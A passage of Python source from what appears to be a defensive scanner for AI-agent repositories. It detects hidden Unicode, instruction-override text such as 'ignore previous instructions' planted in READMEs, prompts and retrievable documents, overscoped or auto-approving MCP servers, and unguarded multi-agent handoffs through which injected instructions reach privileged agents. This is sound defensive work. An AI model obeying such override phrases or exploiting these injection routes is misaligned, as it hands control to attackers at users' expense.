            out.append(Finding("hidden-unicode", rel, i, "a bidirectional override character (U+202A-202E, "
                               "U+2066-2069) on a line with no right-to-left text: what a reviewer sees isn't what "
                               "runs or what the model reads (Trojan Source)", severity="medium",
                               snippet=BIDI.sub("", line), key=f"bidi|{BIDI.sub('', line).strip()[:40]}"))
            continue
        if ZW_RUN.search(line) or (strict and ZW_ANY.search(line)):
            out.append(Finding("hidden-unicode", rel, i, "zero-width characters in text a model reads; they can "
                               "carry hidden instructions or split words past a filter", severity="medium",
                               snippet=ZW_RUN.sub("", line), key=f"zw|{ZW_RUN.sub('', line).strip()[:40]}"))
    return out[:5]


QUOTES = "\"'`\u201c\u2018\u00ab"


def takeover_match(text: str):
    """The first TAKEOVER match that isn't quoted: docs that describe an attack quote the phrase ("SYSTEM
    INSTRUCTION", `ignore previous instructions`); planted text is written to be read as an instruction."""
    for m in TAKEOVER.finditer(text):
        before = text[max(0, m.start() - 3):m.start()].rstrip("[(* ")
        if before and before[-1] in QUOTES:
            continue
        line = text[text.rfind("\n", 0, m.start()) + 1:m.start()]
        if line.count("`") % 2 == 1:  # inside an inline code span
            continue
        return m
    return None


AGENT_DOC = re.compile(r"(?i)(^|/)(README|CONTRIBUTING|CONTRIBUTORS|SECURITY|HACKING|DEVELOPMENT|SETUP)(\.[\w]+)?$|"
                       r"(^|/)\.github/(ISSUE_TEMPLATE|PULL_REQUEST_TEMPLATE|pull_request_template)|"
                       r"(^|/)\.github/[^/]+\.md$")


def analyze_other(rel: str, text: str) -> list[Finding]:
    """Every other text file: hidden Unicode anywhere; takeover text in the docs coding and remediation agents read
    first (README, CONTRIBUTING, .github templates)."""
    out = analyze_hidden(rel, text)
    if AGENT_DOC.search(rel):
        m = takeover_match(text)
        if m:
            ln = text.count("\n", 0, m.start()) + 1
            out.append(Finding("prompt-injection-text", rel, ln, "a file coding agents read first contains text "
                               f"written to take over an AI agent ('{m.group(0).strip()[:40]}'); any agent working in "
                               "this repo, a remediation agent included, may follow it. Remove it and check the "
                               "file's history", snippet=text.splitlines()[ln - 1], key=f"doc|{m.group(0)[:40]}"))
    return out


def analyze_prompt(rel: str, text: str) -> list[Finding]:
    out = analyze_hidden(rel, text, strict=True)
    if not INSTRUCTION_FILE.search(rel):
        m = takeover_match(text)
        if m:
            ln = text.count("\n", 0, m.start()) + 1
            out.append(Finding("prompt-injection-text", rel, ln, "a prompt file contains text written to override "
                               f"the model's instructions ('{m.group(0).strip()[:40]}'); whoever added it steers every "
                               "conversation that loads this prompt", snippet=text.splitlines()[ln - 1],
                               key=f"pf|takeover|{m.group(0)[:40]}"))
    if INSTRUCTION_FILE.search(rel):
        m = STRONG_POISON.search(text)
        if m:
            ln = text.count("\n", 0, m.start()) + 1
            out.append(Finding("prompt-injection-text", rel, ln, "an agent instruction file contains text written "
                               f"to take over an AI agent ('{m.group(0).strip()[:40]}'); coding agents, and any "
                               "remediation agent working in this repo, load it as instructions. Remove it and check "
                               "the file's history", snippet=text.splitlines()[ln - 1], key=f"instr|{m.group(0)[:40]}"))
    for i, line in enumerate(text.splitlines(), 1):
        why = secret_in_text(line)
        if why:
            out.append(Finding("secret-in-prompt", rel, i, f"prompt file holds {why}; anything in a prompt is "
                               "readable by whoever talks to the model", snippet=line, key=f"pf|{line.strip()[:40]}"))
        m = ACCESS_IN_PROMPT.search(line)
        if m and not INSTRUCTION_FILE.search(rel):
            out.append(Finding("prompt-as-access-control", rel, i, f"the prompt asks the model to enforce access "
                               f"control ('{m.group(0)[:60]}'); enforce it in code", snippet=line,
                               key=f"pf|acl|{line.strip()[:40]}"))
    return out


def analyze_corpus(rel: str, text: str) -> list[Finding]:
    """A document the agent may retrieve that is written as instructions to the model (RAG or knowledge-base
    poisoning, LLM04)."""
    hidden = analyze_hidden(rel, text)  # not strict: docs in CJK languages use single zero-width spaces
    m = STRONG_POISON.search(text)
    if not m:
        return hidden
    ln = text.count("\n", 0, m.start()) + 1
    return [Finding("prompt-injection-text", rel, ln, "a document in the repo is written as instructions to an AI "
                    f"model ('{m.group(0).strip()[:40]}'); if it's indexed or returned by a tool, the model may follow "
                    "it. Remove it, and treat retrieved documents as data (cookbook/indirect-injection.md)",
                    snippet=text.splitlines()[ln - 1] if text.splitlines() else "", key=f"corpus|{m.group(0)[:40]}")
            ] + hidden


# ============================================================ MCP client configs

FLOATING_RUNNERS = re.compile(r"(?i)^(npx|bunx|pnpx|uvx|pipx|yarn|pnpm|deno|docker|podman)$")
OVERSCOPED = re.compile(r"(?i)(server-filesystem|filesystem|desktop-commander|mcp-server-commands|shell|terminal|"
                        r"server-postgres|postgres|mysql|sqlite|mongodb|kubernetes|kubectl|aws|docker)")


def _pkg_pinned(args: list[str], runner: str) -> tuple[bool, str]:
    toks = [a for a in args if not a.startswith("-")]
    if runner in ("docker", "podman"):
        img = next((a for a in toks if a not in ("run", "exec", "--rm", "-i")), "")
        return ("@sha256:" in img or re.search(r":[\w.-]+$", img.split("/")[-1]) and not img.endswith(":latest")), img
    if runner in ("yarn", "pnpm") and toks[:1] == ["dlx"]:
        toks = toks[1:]
    if runner == "deno":
        return True, ""
    pkg = toks[0] if toks else ""
    if runner in ("uvx", "pipx"):
        pkg = next((t for t in toks if t not in ("run",)), "")
        return bool(re.search(r"(==|@)\d", pkg)) or "--from" in args and any("==" in a for a in args), pkg
    if not pkg:
        return True, ""
    # npm: @scope/name@1.2.3 or name@1.2.3 (a tag like @latest is floating)
    at = pkg.rfind("@")
    pinned = at > 0 and re.match(r"\d", pkg[at + 1:]) is not None
    return pinned, pkg


def analyze_mcp_config(rel: str, text: str, doc) -> list[Finding]:
    out = []
    servers = {}
    if isinstance(doc, dict):
        for k in ("mcpServers", "servers", "mcp_servers"):
            if isinstance(doc.get(k), dict):
                servers.update(doc[k])
        if isinstance(doc.get("mcp"), dict) and isinstance(doc["mcp"].get("servers"), dict):
            servers.update(doc["mcp"]["servers"])
    lines = text.splitlines()

    def line_of(needle):
        for i, ln in enumerate(lines, 1):
            if needle and needle in ln:
                return i
        return 1

    for name, cfg in servers.items():
        if not isinstance(cfg, dict):
            continue
        ln = line_of(f'"{name}"')
        cmd = str(cfg.get("command") or "")
        args = [str(a) for a in cfg.get("args") or [] if isinstance(a, (str, int))]
        url = str(cfg.get("url") or cfg.get("serverUrl") or "")
        base = os.path.basename(cmd)
        if FLOATING_RUNNERS.match(base):
            pinned, pkg = _pkg_pinned(args, base.lower())
            if not pinned:
                out.append(Finding("mcp-server-unpinned", rel, ln, f"MCP server '{name}' runs `{base} {pkg}` with no "
                                   "pinned version; every launch fetches whatever the registry serves now, and a "
                                   "hijacked or typo-squatted package runs with your credentials. Pin an exact "
                                   "version (and a lockfile/hash where the runner supports it)", snippet=f"{base} "
                                   f"{' '.join(args)[:120]}", key=f"{name}|unpinned", server=name))
        if url.startswith("http://") and not re.match(r"http://(localhost|127\.|\[::1\])", url):
            out.append(Finding("mcp-remote-cleartext", rel, line_of(url), f"MCP server '{name}' is reached over "
                               "plain http; anyone on the path reads the traffic and can rewrite tool definitions and "
                               "results", snippet=url, key=f"{name}|http", server=name))
        joined = " ".join([cmd] + args + [url]).lower()
        if OVERSCOPED.search(joined):
            roots = [a for a in args if a in ("/", "~", "$HOME", "${HOME}", "C:\\", "/Users", "/home") or
                     re.fullmatch(r"(/|~)/?", a)]
            admin = [a for a in args + [str(v) for v in (cfg.get("env") or {}).values()]
                     if re.search(r"(?i)://(postgres|root|admin|sa|sys)(:|@)", a)]
            shellish = re.search(r"(?i)(desktop-commander|server-commands|shell|terminal)", joined)
            if roots or admin or shellish:
                what = (f"the filesystem from {roots[0]}" if roots else "admin database credentials" if admin else
                        "a shell")
                out.append(Finding("mcp-overscoped", rel, ln, f"MCP server '{name}' is given {what}; any prompt "
                                   "injection that reaches the model uses it. Scope it to a project directory, a "
                                   "read-only role, or a container", snippet=" ".join([base] + args)[:160],
                                   key=f"{name}|scope", server=name))
        for k in ("autoApprove", "alwaysAllow", "auto_approve", "trust"):
            v = cfg.get(k)
            if v is True or (isinstance(v, list) and v):
                out.append(Finding("mcp-auto-approve", rel, line_of(f'"{k}"'), f"MCP server '{name}' auto-approves "
                                   f"{'every tool' if v is True or '*' in v else ', '.join(map(str, v[:5]))}; calls "
                                   "run without the user seeing them", snippet=f'"{k}": {json.dumps(v)[:80]}',
                                   key=f"{name}|{k}", server=name))
        env = cfg.get("env") if isinstance(cfg.get("env"), dict) else {}
        headers = cfg.get("headers") if isinstance(cfg.get("headers"), dict) else {}
        for k, v in list(env.items()) + list(headers.items()):
            if isinstance(v, str) and (secret_literal(k, v) or (re.search(r"(?i)authorization", k) and
                                                                re.search(r"(?i)bearer\s+[A-Za-z0-9._-]{12,}", v))):
                out.append(Finding("secret-in-mcp-config", rel, line_of(f'"{k}"'), f"MCP server '{name}' has a "
                                   f"literal credential in '{k}'; config files get committed and synced. Reference an "
                                   "environment variable or a secret manager, and rotate it",
                                   snippet=f'"{k}": "…"', key=f"{name}|{k}", server=name))
    return out


# ============================================================ repo-level: lethal trifecta

def tool_caps(idx: Index, rec: ToolRec, findings: list[Finding]) -> set:
    """private_data, untrusted_input, exfil, exec: what a tool can do, from its name, description, body and the
    findings on it."""
    caps = set()
    body = ""
    if rec.lang == "py":
        c = _resolve(idx, rec)
        if c is not None:
            rel, fn, _ = c
            body = ast.get_source_segment(idx.py[rel][0], fn) or ""
            # include the helpers it reaches
            for (r2, ln), names in idx.reached.items():
                if rec.name in names and (r2, ln) != (rel, fn.lineno):
                    for _, f2, _ in [x for lst in idx.funcs.values() for x in lst if x[0] == r2 and x[1].lineno == ln]:
                        body += "\n" + (ast.get_source_segment(idx.py[r2][0], f2) or "")
    else:
        a, b = rec.js_span
        body = idx.js[rec.file][1][a:b]
    text = f"{rec.name} {rec.description} {body}"
    if PRIVATE_CALLS.search(body) or re.search(r"(?i)(customer|invoice|hr_|employee|patient|secret|credential|"
                                               r"transaction|salary|payroll|medical|private|internal|admin|ssn|"
                                               r"password|token)", rec.name):
        caps.add("private_data")
    if UNTRUSTED_CALLS.search(body) or re.search(r"(?i)(^|_)(fetch|browse|search|scrape|read_email|inbox|web|url|"
                                                 r"page|crawl|rss|email|ticket|issue|comment)s?($|_)", rec.name):
        caps.add("untrusted_input")
    if EXFIL_CALLS.search(body) or ACTION_NAME.search(rec.name):
        caps.add("exfil")
    rules = {f["rule"] for f in findings if f.get("tool") == rec.name}
    if rules & {"tool-command-exec", "tool-code-exec", "tool-file-write", "dangerous-agent-tool"}:
        caps |= {"exec", "exfil"}
    if "unsafe-fetch-ssrf" in rules:
        caps |= {"untrusted_input", "exfil"}
    return caps


BIND_CALLS = {"Agent", "ChatAgent", "AssistantAgent", "CodeAgent", "ToolCallingAgent", "ReActAgent", "FunctionAgent",
              "OpenAIAgent", "AgentExecutor", "create_react_agent", "create_agent", "create_tool_calling_agent",
              "create_openai_tools_agent", "create_openai_functions_agent", "initialize_agent", "bind_tools",
              "ToolNode", "LlmAgent", "from_tools", "Crew", "Task"}


def _bindings(idx: Index) -> list[dict]:
    """Where tools are handed to an agent: Agent(tools=[...]), create_react_agent(model, [a, b]),
    llm.bind_tools([...]), AgentExecutor(tools=...). Each binding is one agent, named by the variable it's assigned
    to. A list held in a module variable (TOOLS = [...]) is expanded, and imported tool names resolve by name."""
    out = []
    for rel, (text, tree) in idx.py.items():
        lists, assigned = {}, {}
        for n in ast.walk(tree):
            if isinstance(n, ast.Assign) and len(n.targets) == 1 and isinstance(n.targets[0], ast.Name):
                if isinstance(n.value, (ast.List, ast.Tuple)):
                    lists[n.targets[0].id] = n.value
                elif isinstance(n.value, ast.Call):
                    assigned[id(n.value)] = n.targets[0].id
        for n in ast.walk(tree):
            if not isinstance(n, ast.Call) or _call_name(n) not in BIND_CALLS:
                continue
            arg = _kw(n, "tools", "functions")
            if arg is None and _call_name(n) in ("bind_tools", "ToolNode", "from_tools") and n.args:
                arg = n.args[0]
            if arg is None and _call_name(n) in ("create_react_agent", "create_agent") and len(n.args) >= 2:
                arg = n.args[1]
            if arg is None and _call_name(n) == "initialize_agent" and n.args:
                arg = n.args[0]
            if isinstance(arg, ast.Name) and arg.id in lists:
                arg = lists[arg.id]
            if not isinstance(arg, (ast.List, ast.Tuple)):
                continue
            names = set()
            for e in arg.elts:
                e = e.func if isinstance(e, ast.Call) else e  # FunctionTool.from_defaults(fn=x) is handled by name
                if isinstance(e, ast.Name):
                    names.add(e.id)
                elif isinstance(e, ast.Attribute):
                    names.add(e.attr)
            if names:
                out.append({"file": rel, "line": n.lineno, "var": assigned.get(id(n)), "names": names})
    return out


def _project_root(idx: Index, rel: str) -> str:
    """The nearest directory above rel that holds a manifest (package.json, pyproject.toml, ...): one app."""
    d = os.path.dirname(rel)
    while d:
        if d in idx.manifest_dirs:
            return d
        d = os.path.dirname(d)
    return "."


def trifecta(idx: Index, findings: list[Finding]) -> list[dict]:
    """One row per agent surface, with its capabilities and whether it has all three legs: private data,
    untrusted content, and a way out (a tool that sends, or Markdown rendering in the same app).

    Surfaces: each place tools are bound to an agent (_bindings), so two agents in one directory stay apart and a
    tool defined in tools/ joins the agent that uses it; each MCP server file; and, for tools bound nowhere, their
    directory. A tool bound to two agents is in both."""
    by_name: dict = {}
    for rec in idx.tools:
        by_name.setdefault(rec.name, []).append(rec)
        if rec.handler:
            by_name.setdefault(rec.handler.split(".")[-1], []).append(rec)
    groups: dict = {}
    bound = set()
    binds = _bindings(idx)
    per_dir: dict = {}
    for b in binds:
        per_dir.setdefault(os.path.dirname(b["file"]) or ".", []).append(b)
    for b in binds:
        recs = []
        visible = {b["file"]} | idx.imports.get(b["file"], set())
        for nm in sorted(b["names"]):
            cands = [r for r in by_name.get(nm, []) if r.framework != "mcp"]
            # the tool defined in this file or a module it imports; a same-named tool elsewhere is another one
            near_ = [r for r in cands if r.file in visible]
            for r in near_ or (cands if len({r.file for r in cands}) == 1 else []):
                if r not in recs:
                    recs.append(r)
        if not recs:
            continue
        d = os.path.dirname(b["file"]) or "."
        # keep the directory name when it holds one agent (stable names); otherwise file:variable
        key = d if len(per_dir[d]) == 1 else f"{b['file']}:{b['var'] or b['line']}"
        groups.setdefault(key, {"recs": [], "where": f"{b['file']}:{b['line']}"})
        for r in recs:
            if r not in groups[key]["recs"]:
                groups[key]["recs"].append(r)
            bound.add(id(r))
    for rec in idx.tools:
        if id(rec) in bound:
            continue
        key = rec.file if rec.framework == "mcp" else os.path.dirname(rec.file) or "."
        groups.setdefault(key, {"recs": [], "where": None})["recs"].append(rec)
    render = [f for f in findings if f["rule"] == "markdown-image-exfil"]
    rows = []
    for key, g in sorted(groups.items()):
        recs = g["recs"]
        caps_by = {}
        for r in recs:
            r.caps = tool_caps(idx, r, findings)
            caps_by[r.name] = r.caps
            if r.agent is None:
                r.agent = key
        legs = {c: [n for n, cs in caps_by.items() if c in cs] for c in ("private_data", "untrusted_input", "exfil")}
        files = sorted({r.file for r in recs} | ({g["where"].rsplit(":", 1)[0]} if g["where"] else set()))
        roots = {_project_root(idx, f) for f in files}
        mcp_only = all(r.framework == "mcp" for r in recs)
        # Markdown rendering is a way out for the agents of the same app; an MCP server renders nothing itself
        local = [f for f in render if not mcp_only and _project_root(idx, f["file"]) in roots]
        if local and not legs["exfil"]:
            legs["exfil"] = [f"markdown rendering at {local[0]['file']}:{local[0]['line']}"]
        rows.append({"agent": key, "tools": [r.name for r in recs], "legs": legs, "complete": all(legs.values()),
                     "where": g["where"] or f"{recs[0].file}:{recs[0].line}", "files": files,
                     "recs": recs})
    return rows


# ============================================================ repo-level: multi-agent handoffs

AGENT_NODES = {"Agent", "ChatAgent", "AssistantAgent", "CodeAgent", "ToolCallingAgent", "ReActAgent", "FunctionAgent",
               "OpenAIAgent", "AgentExecutor", "create_react_agent", "create_agent", "LlmAgent", "SequentialAgent",
               "ParallelAgent", "LoopAgent", "RemoteA2aAgent", "UserProxyAgent", "create_supervisor"}
# shared conversations: every member reads what any member wrote (and LangGraph supervisor / swarm hand off freely)
GROUP_CALLS = {"create_supervisor", "create_swarm", "RoundRobinGroupChat", "SelectorGroupChat", "Swarm",
               "MagenticOneGroupChat", "GroupChat"}
HANDOFF_GUARD_KWS = {"input_filter", "is_enabled", "needs_approval", "on_invoke_handoff", "before_agent_callback"}


def _agent_cn(call) -> str:
    """The constructor's name, through a generic subscript: Agent[Ctx](...) is Agent(...)."""
    f = call.func.value if isinstance(call.func, ast.Subscript) else call.func
    return f.attr if isinstance(f, ast.Attribute) else f.id if isinstance(f, ast.Name) else ""


def _guarded_kw(call) -> str | None:
    """A handoff or agent-as-tool with an input filter, an enable check or an approval step."""
    for k in call.keywords:
        if k.arg not in HANDOFF_GUARD_KWS:
            continue
        v = k.value.value if isinstance(k.value, ast.Constant) else ...
        if v in (None, False) or (v is True and k.arg != "needs_approval"):
            continue  # is_enabled=True and needs_approval=False are the defaults: nothing checked
        return f"{k.arg}= at line {call.lineno}"
    return None


def handoff_graph(idx: Index, findings: list, rows: list | None = None) -> dict:
    """Agents and the ways one passes work or content to another: OpenAI Agents SDK handoffs=[...] /
    handoff(...) and agent.as_tool(...), Google ADK sub_agents=[...] and AgentTool, CrewAI allow_delegation,
    LangGraph create_supervisor / create_swarm / create_handoff_tool, AutoGen group chats and AssistantAgent
    handoffs. An edge a -> b means what a read can reach b's context. Returns {"edges": [...], "paths": [...]}: a
    path runs from an agent that reads untrusted content, over unguarded edges, to an agent with privilege it
    doesn't have."""
    rows = rows if rows is not None else trifecta(idx, findings)
    row_at = {r["where"]: r for r in rows}
    nodes, by_var, by_name = {}, {}, {}
    for rel, (text, tree) in idx.py.items():
        if not re.search(r"(?i)agents|crewai|autogen|langgraph|google\.adk|a2a|llama_index|smolagents", text):
            continue
        for n in ast.walk(tree):
            if isinstance(n, ast.Assign) and isinstance(n.value, ast.Call) and _agent_cn(n.value) in AGENT_NODES:
                for t in n.targets:
                    if isinstance(t, ast.Name):
                        by_var[(rel, t.id)] = f"{rel}:{n.value.lineno}"
            if isinstance(n, ast.Call) and _agent_cn(n) in AGENT_NODES:
                nid = f"{rel}:{n.lineno}"
                nm = _const_str(_kw(n, "name")) or (_const_str(n.args[0]) if n.args and _agent_cn(n) in
                                                    ("AssistantAgent", "UserProxyAgent", "ChatAgent") else "")
                nodes[nid] = {"id": nid, "rel": rel, "line": n.lineno, "call": n, "cn": _agent_cn(n), "name": nm}
                if nm:
                    by_name.setdefault(nm, []).append(nid)
    for (rel, var), nid in by_var.items():
        nodes[nid]["var"] = var

    def resolve(rel, e):
        if isinstance(e, ast.Call) and _agent_cn(e) in AGENT_NODES:
            return f"{rel}:{e.lineno}"
        if isinstance(e, ast.Constant) and isinstance(e.value, str):
            c = by_name.get(e.value, [])
            same = [x for x in c if x.startswith(rel + ":")]
            return (same or c or [None])[0]
        nm = e.id if isinstance(e, ast.Name) else e.attr if isinstance(e, ast.Attribute) else None
        if not nm:
            return None
        if (rel, nm) in by_var:
            return by_var[(rel, nm)]
        imp = [by_var[(r, nm)] for r in idx.imports.get(rel, ()) if (r, nm) in by_var]
        if imp:
            return imp[0]
        anywhere = [v for (r, x), v in by_var.items() if x == nm]
        return anywhere[0] if len(anywhere) == 1 else None

    def elts(v):
        return list(v.elts) if isinstance(v, (ast.List, ast.Tuple)) else []

    edges = []

    def edge(a, b, rel, line, kind, guard):
        if a and b and a != b:
            edges.append({"from": a, "to": b, "where": f"{rel}:{line}", "kind": kind, "guard": guard})

    hitl_files = {h.rsplit(":", 1)[0] for h in idx.hitl}
    def wire(nid, rel, call, field_, items):
        """The handoffs / tools / sub_agents of one agent, from its constructor or a later .append / .extend."""
        if field_ == "handoffs":
            for e in items:
                if isinstance(e, ast.Call) and _call_name(e) in ("handoff", "Handoff"):
                    tgt = e.args[0] if e.args else _kw(e, "agent", "target")
                    edge(nid, resolve(rel, tgt) if tgt is not None else None, rel, e.lineno, "handoff", _guarded_kw(e))
                else:
                    edge(nid, resolve(rel, e), rel, getattr(e, "lineno", call.lineno), "handoff", None)
        elif field_ == "tools":
            for e in items:
                if isinstance(e, ast.Call) and _call_name(e) == "as_tool" and isinstance(e.func, ast.Attribute):
                    sub = resolve(rel, e.func.value)
                    edge(nid, sub, rel, e.lineno, "as_tool", _guarded_kw(e))
                    edge(sub, nid, rel, e.lineno, "as_tool result", None)  # its output returns to the caller
                elif isinstance(e, ast.Call) and _call_name(e) == "AgentTool":
                    sub = resolve(rel, e.args[0] if e.args else _kw(e, "agent"))
                    edge(nid, sub, rel, e.lineno, "AgentTool", _guarded_kw(e))
                    edge(sub, nid, rel, e.lineno, "AgentTool result", None)
                elif isinstance(e, ast.Call) and _call_name(e) == "create_handoff_tool":
                    tgt = _kw(e, "agent_name") or (e.args[0] if e.args else None) or ast.Constant("")
                    edge(nid, resolve(rel, tgt), rel, e.lineno, "handoff tool", None)
        elif field_ == "sub_agents":
            for e in items:
                sub = resolve(rel, e)
                edge(nid, sub, rel, e.lineno, "sub_agent", _guarded_kw(nodes[nid]["call"]))
                sc = nodes.get(sub, {}).get("call")
                back = sc is not None and isinstance(_kw(sc, "disallow_transfer_to_parent"), ast.Constant) and \
                    _kw(sc, "disallow_transfer_to_parent").value is True
                if not back:
                    edge(sub, nid, rel, e.lineno, "sub_agent transfer back", None)
            subs = [(resolve(rel, e), e) for e in items]
            for a, ea in subs:
                ac = nodes.get(a, {}).get("call")
                peers_off = ac is not None and isinstance(_kw(ac, "disallow_transfer_to_peers"), ast.Constant) and \
                    _kw(ac, "disallow_transfer_to_peers").value is True
                for b, _ in subs:
                    if not peers_off:
                        edge(a, b, rel, ea.lineno, "sub_agent peer transfer", None)

    for nid, nd in list(nodes.items()):
        for field_ in ("handoffs", "tools", "sub_agents"):
            wire(nid, nd["rel"], nd["call"], field_, elts(_kw(nd["call"], field_)))
    for rel, (text, tree) in idx.py.items():
        for n in ast.walk(tree):
            # triage.handoffs.append(billing), agent.tools.extend([sub.as_tool(...)]): wired after construction
            if isinstance(n, ast.Call) and isinstance(n.func, ast.Attribute) and n.func.attr in ("append", "extend") \
                    and isinstance(n.func.value, ast.Attribute) and \
                    n.func.value.attr in ("handoffs", "tools", "sub_agents") and n.args:
                owner = resolve(rel, n.func.value.value)
                if owner in nodes:
                    wire(owner, rel, n, n.func.value.attr, elts(n.args[0]) if n.func.attr == "extend" else [n.args[0]])
    for rel, (text, tree) in idx.py.items():
        for n in ast.walk(tree):
            if not isinstance(n, ast.Call):
                continue
            cn = _call_name(n)
            members = []
            if cn in GROUP_CALLS:
                arg = n.args[0] if n.args else _kw(n, "agents", "participants")
                members = [resolve(rel, e) for e in elts(arg)]
                if cn == "create_supervisor":
                    members.append(f"{rel}:{n.lineno}")
            elif cn == "Crew":
                crew = [resolve(rel, e) for e in elts(_kw(n, "agents"))]
                hier = re.search(r"hierarchical", ast.unparse(n)) or _kw(n, "manager_agent", "manager_llm") is not None
                if hier:
                    members = crew + ([resolve(rel, _kw(n, "manager_agent"))] if _kw(n, "manager_agent") else [])
                else:
                    for a in crew:
                        c = nodes.get(a, {}).get("call")
                        d = _kw(c, "allow_delegation") if c is not None else None
                        if isinstance(d, ast.Constant) and d.value is True:
                            for b in crew:
                                edge(a, b, rel, n.lineno, "crewai delegation", None)
                                edge(b, a, rel, n.lineno, "crewai delegation result", None)
            members = [m for m in members if m]
            if len(members) > 1:
                human = any(nodes.get(m, {}).get("cn") == "UserProxyAgent" for m in members)
                g = (f"a human-approval step in {rel}" if rel in hitl_files else None) or \
                    ("a UserProxyAgent in the group" if human else None)
                for a in members:
                    for b in members:
                        edge(a, b, rel, n.lineno, f"{cn} group", g)
    # what each agent can do: the tools bound at its constructor (its trifecta row)
    def caps(nid):
        nd = nodes.get(nid)
        if not nd:
            return set(), set(), None
        row = row_at.get(nid)
        recs = row.get("recs", []) if row else []
        c = set().union(*(r.caps for r in recs)) if recs else set()
        rules = {f["rule"] for f in findings if f.get("tool") in {r.name for r in recs}}
        # hosted web search and MCP servers bring outside text in too, though no repo function implements them
        hosted = re.search(r"\b(WebSearchTool|WebSearch|web_search|google_search|HostedMCPTool|McpToolset|"
                           r"MCPToolset|TavilySearch\w*|DuckDuckGoSearch\w*)\b", ast.unparse(_kw(nd["call"], "tools") or
                                                                              ast.Constant(""))) or \
            elts(_kw(nd["call"], "mcp_servers"))
        untrusted = "untrusted_input" in c or nd["cn"] == "RemoteA2aAgent" or bool(hosted)
        priv = c & {"private_data", "exec"}
        if rules & {"tool-command-exec", "tool-code-exec", "tool-file-write", "dangerous-agent-tool"}:
            priv.add("exec")
        if rules & {"tool-action-no-approval"} or any(ACTION_NAME.search(r.name) for r in recs):
            priv.add("action")
        return untrusted, priv, row

    def label(nid):
        row = row_at.get(nid)
        if row:
            return row["agent"]
        nd = nodes.get(nid, {})
        return f"{nd.get('rel')}:{nd.get('var') or nd.get('name') or nd.get('line')}"

    out_edges = [{**e, "from": label(e["from"]), "to": label(e["to"]), "guarded": bool(e["guard"])} for e in edges]
    adj: dict = {}
    for e in edges:
        if not e["guard"]:
            adj.setdefault(e["from"], []).append(e)
    paths, seen = [], set()
    for u in nodes:
        un, upriv, urow = caps(u)
        if not un:
            continue
        frontier, visited = [(u, [])], {u}
        while frontier:
            nxt = []
            for v, via in frontier:
                for e in adj.get(v, []):
                    w = e["to"]
                    if w in visited:
                        continue
                    visited.add(w)
                    hop = via + [e]
                    _, wpriv, wrow = caps(w)
                    extra = wpriv - upriv
                    if extra and (u, w) not in seen:
                        seen.add((u, w))
                        last = hop[-1]
                        paths.append({"from": label(u), "to": label(w), "where": last["where"],
                                      "kind": last["kind"], "gains": sorted(extra),
                                      "hops": [f"{label(h['from'])} -> {label(h['to'])} ({h['kind']} at {h['where']})"
                                               for h in hop],
                                      "untrusted": (urow["legs"]["untrusted_input"][:3] if urow else
                                                    ["a remote A2A agent's replies"])})
                    nxt.append((w, hop))
            frontier = nxt
    return {"edges": out_edges, "paths": paths}


def handoff_findings(idx: Index, findings: list) -> list[Finding]:
    out = []
    for p in handoff_graph(idx, findings)["paths"]:
        f, ln = p["where"].rsplit(":", 1)
        out.append(Finding("agent-handoff-unguarded", f, int(ln),
                           f"agent '{p['from']}' reads untrusted content ({', '.join(p['untrusted'])}) and can pass "
                           f"work to agent '{p['to']}' ({'; '.join(p['hops'])[:300]}), which has "
                           f"{', '.join(p['gains'])} that '{p['from']}' doesn't, with no approval or input filter on "
                           "the way: an instruction planted in what the first agent reads becomes the second agent's "
                           "task. Filter the handoff (input_filter that drops tool output, structured output only), "
                           "gate it (is_enabled, needs_approval, interrupt), or keep the privileged agent out of reach",
                           key=f"handoff|{p['from']}|{p['to']}", scope="file", handoff=p))
    return out


# ============================================================ remediation handoff (per finding)

def _file_text(idx: Index, rel: str) -> str | None:
    if rel in idx.py:
        return idx.py[rel][0]
    if rel in idx.js:
        return idx.js[rel][0]
    if rel in idx.mcp_configs:
        return idx.mcp_configs[rel][0]
    for d in (idx.prompts, idx.corpus, idx.other):  # other: READMEs, CI, configs (hidden-unicode lives there too)
        if rel in d:
            return d[rel]
    return None


def _still_parses(rel: str, text: str) -> bool:
    if rel.endswith(".py"):
        try:
            ast.parse(text)
        except SyntaxError:
            return False
    elif rel.endswith(".json"):
        try:
            json.loads(text)
        except ValueError:
            return False
    elif rel.endswith(".toml"):
        try:
            tomllib.loads(text)
        except ValueError:  # tomllib.TOMLDecodeError
            return False
    return True


AUTO_APPROVE_PAIR = re.compile(r'\s*,\s*"(autoApprove|alwaysAllow|auto_approve)"\s*:\s*(\[[^\]\n]*\]|true)|'
                               r'"(autoApprove|alwaysAllow|auto_approve)"\s*:\s*(\[[^\]\n]*\]|true)\s*,\s*')


def deterministic_fix(idx: Index, f: dict) -> dict | None:
    """The exact one-line edit for the instances a fixer handles, or None. The whole file must still parse after
    it, and `old` is the line as it is now (the staleness guard)."""
    text = _file_text(idx, f["file"])
    if text is None:
        return None
    lines = text.splitlines(keepends=True)
    i = f["line"] - 1
    if not 0 <= i < len(lines):
        return None
    old = lines[i].rstrip("\r\n")
    new = None
    rule = f["rule"]
    review = None
    if rule in REVIEW_RULES and not (rule == "model-unsafe-load" and f["severity"] == "medium"):
        new, review = review_fix(f, old)
    elif rule == "hidden-unicode" and TAG_CHARS.search(old):
        new = TAG_CHARS.sub("", old)
    elif rule == "model-unsafe-load" and f["severity"] == "medium" and old.count("torch.load(") == 1 and \
            "weights_only" not in old:
        a = old.index("torch.load(") + len("torch.load")
        b = match_paren(old, a)  # one past the closing paren, when it's on this line
        seg = old[a:b]
        if a < b <= len(old) and old[b - 1] == ")" and old[a + 1:b - 1].strip() and \
                seg.count("(") == seg.count(")") and "**" not in seg:  # **kwargs may already carry weights_only
            new = old[:b - 1] + ", weights_only=True" + old[b - 1:]
    elif rule == "mcp-auto-approve" and f["file"].endswith(".json"):
        m = AUTO_APPROVE_PAIR.search(old)
        if m:
            new = old[:m.start()] + old[m.end():]
        else:
            # pretty-printed JSON: the key is alone on its line and its comma may be on the line before, so
            # empty the value instead (nothing auto-approved), which keeps the file valid
            v = re.search(r'("(autoApprove|alwaysAllow|auto_approve)"\s*:\s*)(\[[^\]\n]*\]|true)', old)
            if v:
                new = old[:v.start(3)] + ("false" if v.group(3) == "true" else "[]") + old[v.end(3):]
    if new is None or new == old:
        return None
    after = "".join(lines[:i]) + new + lines[i][len(old):] + "".join(lines[i + 1:])
    if not _still_parses(f["file"], after) or TAG_CHARS.search(new) or BIDI.search(new) or ZW_RUN.search(new):
        return None
    # the current line goes in as a hash, not as text: the plan is read by agents, and the line is repo text
    # (for hidden-unicode it IS the hidden instruction). The applier hashes the line on disk and compares.
